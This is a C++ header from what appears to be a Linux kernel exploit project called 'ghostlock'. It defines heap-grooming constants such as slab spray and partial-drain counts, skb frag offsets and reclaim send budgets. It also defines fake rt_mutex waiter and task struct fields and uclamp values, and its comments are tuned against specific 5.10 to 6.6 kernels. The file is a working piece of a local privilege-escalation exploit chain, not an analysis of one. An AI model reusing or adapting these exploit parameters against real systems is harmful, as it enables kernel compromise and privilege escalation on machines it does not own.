#ifndef GHOSTLOCK_KERNEL_CONSTANTS_HPP
#define GHOSTLOCK_KERNEL_CONSTANTS_HPP

#include <cstddef>
#include <cstdint>

#include "kernel/offset.h"

namespace ghostlock::kernel {
    inline constexpr unsigned PAGE_SHIFT = 12;
    inline constexpr unsigned long PAGE_SIZE = 1UL << PAGE_SHIFT;
    inline constexpr unsigned KS_PAGE_SIZE = 4096;
    inline constexpr unsigned long long KS_PAGE_MASK = 0xfffULL;

    inline constexpr long long SKB_DATA_DELTA = -0xe80LL;
    inline constexpr unsigned long MM_STRUCT_SZ = 0x500;

    /* The compiled page-path geometry: the 8-CPU order on every sampled
     * family. prepare_kernel_page() derives the runtime order (kernelsnitch/
     * slab_order.h); these constants stay the default and the tcp payload's
     * requirement. */
    inline constexpr unsigned MM_ORDER = 3;
    /* Must exceed the mm cache's per-CPU partial drain threshold: cpu_partial
     * is 13 objects on 5.10 (2 slabs on 6.1/6.6). prepare_ctxs() frees one
     * object in each of (1 + MM_PARTIALS) spray slabs, and the chain only
     * drains after enough full->partial freezes; below the threshold the
     * emptied leak slab stays frozen on the per-CPU list and is never
     * discarded to the buddy, so the UMH carrier page never reaches the
     * reclaim send (diting 5.10.236: 5 misses, 16 delivers). */
    inline constexpr unsigned MM_PARTIALS = 16;

    inline constexpr unsigned long ORDER3_SIZE = PAGE_SIZE << MM_ORDER;
    inline constexpr unsigned long SKB_SEND_SIZE = ORDER3_SIZE * 2;
    /* The post-close reclaim budget: the residual order-3 entries left by the
     * delivery drain (margin 8, plan §5.2.2) are consumed one frag per send
     * before the reclaimed block is reached, so the budget must exceed the
     * margin. 16 sends of 64 KiB also fit the reclaim socket's 1 MiB sndbuf
     * (~15 accepted) and measured delivery used 16. */
    inline constexpr unsigned SKB_RECLAIM_SENDS = 16;
    inline constexpr unsigned long FOPS_TABLE_OFF = FOPS_OFF;
    /* Offset of the skb frag page inside the send buffer. On this family the
     * AF_UNIX stream send splits the iovec as 0xE80 bytes of skb linear data
     * followed by a 32 KiB order-3 frag, so the frag page carries user[0xE80..]
     * (`hl=0xe80 dl=0x8000 mpo=3`, measured on the diting 5.10.236).
     *
     * That shift is ALREADY encoded in the payload layout: the objects are
     * addressed from payload_base = base - 0xE80 with LOCK_OFF = 0xE80, so a
     * fill at buffer offset LOCK_OFF from the chunk start lands on page 0.
     * Chunk bias must therefore stay 0 for this layout -- adding 0xE80 here
     * double-shifts the delivered page (the fake lock and owner go to
     * page+0xE80, page 0 stays zero, and `[9]` bails with no insert store).
     * The tcp layout is different and uses its own 0xE80 bias at the call
     * site (payload_delta 0, TCP_* offsets). */
    inline constexpr int32_t SKB_FRAG_BIAS = 0;

    inline constexpr int32_t FAKE_TASK_PRIO = 120;
    inline constexpr int32_t FAKE_WAITER_PRIO = 140;
    /* `unsigned int wake_state` exists in `struct rt_mutex_waiter` only from 5.15
     * on (5.10's +0x40 is `int prio` and +0x44 is padding; 5.15 put wake_state at
     * +0x40 and moved prio to +0x44). Where a family has the field, the pair is
     * packed into one 64-bit word as (prio << 32) | wake_state, and TASK_NORMAL is
     * the value upstream used -- see waiter_prio_word() in memory/payload_builder.h
     * and docs/analysis/waiter-layout-family-gating-plan.md. */
    inline constexpr uint32_t FAKE_WAITER_WAKE_STATE = 3;

    /* Family-correct `prio` word for waiter+0x40, where the eleven-word waiter
     * strip is built (memory/payload_builder.h's kWaiterBytes list). 5.10 has
     * `int prio` there with +0x44 as padding; 5.15/6.1 put `unsigned int
     * wake_state` at +0x40 and `prio` at +0x44, packed upstream into one word as
     * (prio << 32) | wake_state. `packed_wake_state` comes from the profile
     * (Profile::compact_waiter_has_wake_state) -- never write this word by hand:
     * the wrong shape reads as prio = 0 (highest) and silently disables the
     * prio-gate arm on 5.15/6.1. See docs/analysis/waiter-layout-family-gating-plan.md. */
    [[nodiscard]] inline constexpr uint64_t waiter_prio_word(uint64_t prio,
                                                             bool packed_wake_state) noexcept {
        return packed_wake_state ? ((prio << 32) | FAKE_WAITER_WAKE_STATE) : prio;
    }
    inline constexpr unsigned FAKE_TASK_UCLAMP_REQ_OFF = 0x350;
    inline constexpr unsigned FAKE_TASK_UCLAMP_OFF = 0x358;
    inline constexpr unsigned FAKE_UCLAMP_ACTIVE_BIT = 16;
    inline constexpr unsigned FAKE_UCLAMP_MIN_ACTIVE = 1U << FAKE_UCLAMP_ACTIVE_BIT;
    inline constexpr unsigned FAKE_UCLAMP_MAX_ACTIVE =
            (1024U | (19U << 11) | (1U << FAKE_UCLAMP_ACTIVE_BIT));

    inline constexpr unsigned TASK_COMM_LEN = 16;

    /* `select_stack_route.h` keeps a host-safe fallback macro under this name, so a
 * TU that includes it before common.h must not also declare the constexpr. */
#ifndef PSELECT_ROUTE_NFDS
    inline constexpr unsigned PSELECT_ROUTE_NFDS = 320;
#endif
    inline constexpr int32_t PSELECT_CONSUMER_NICE = 19;
    inline constexpr unsigned PSELECT_CONSUMER_SETTLE_USEC = 250000;

    struct local_sched_attr {
        uint32_t size;
        uint32_t sched_policy;
        uint64_t sched_flags;
        int32_t sched_nice;
        uint32_t sched_priority;
        uint64_t sched_runtime;
        uint64_t sched_deadline;
        uint64_t sched_period;
    };

    /* Measured direct-map end (defaults to the built-in bound). */
    extern uint64_t g_direct_map_end;

    /* System RAM banks from the cached iomem dump, as direct-map VAs. Empty
     * when the cache is absent or unusable; the leak then scans the span. */
    struct direct_map_bank {
        uint64_t start;
        uint64_t end;
    };
    inline constexpr std::size_t MAX_DIRECT_MAP_BANKS = 32;
    extern direct_map_bank g_direct_map_banks[MAX_DIRECT_MAP_BANKS];
    extern std::size_t g_direct_map_bank_count;
} // namespace ghostlock::kernel

#endif
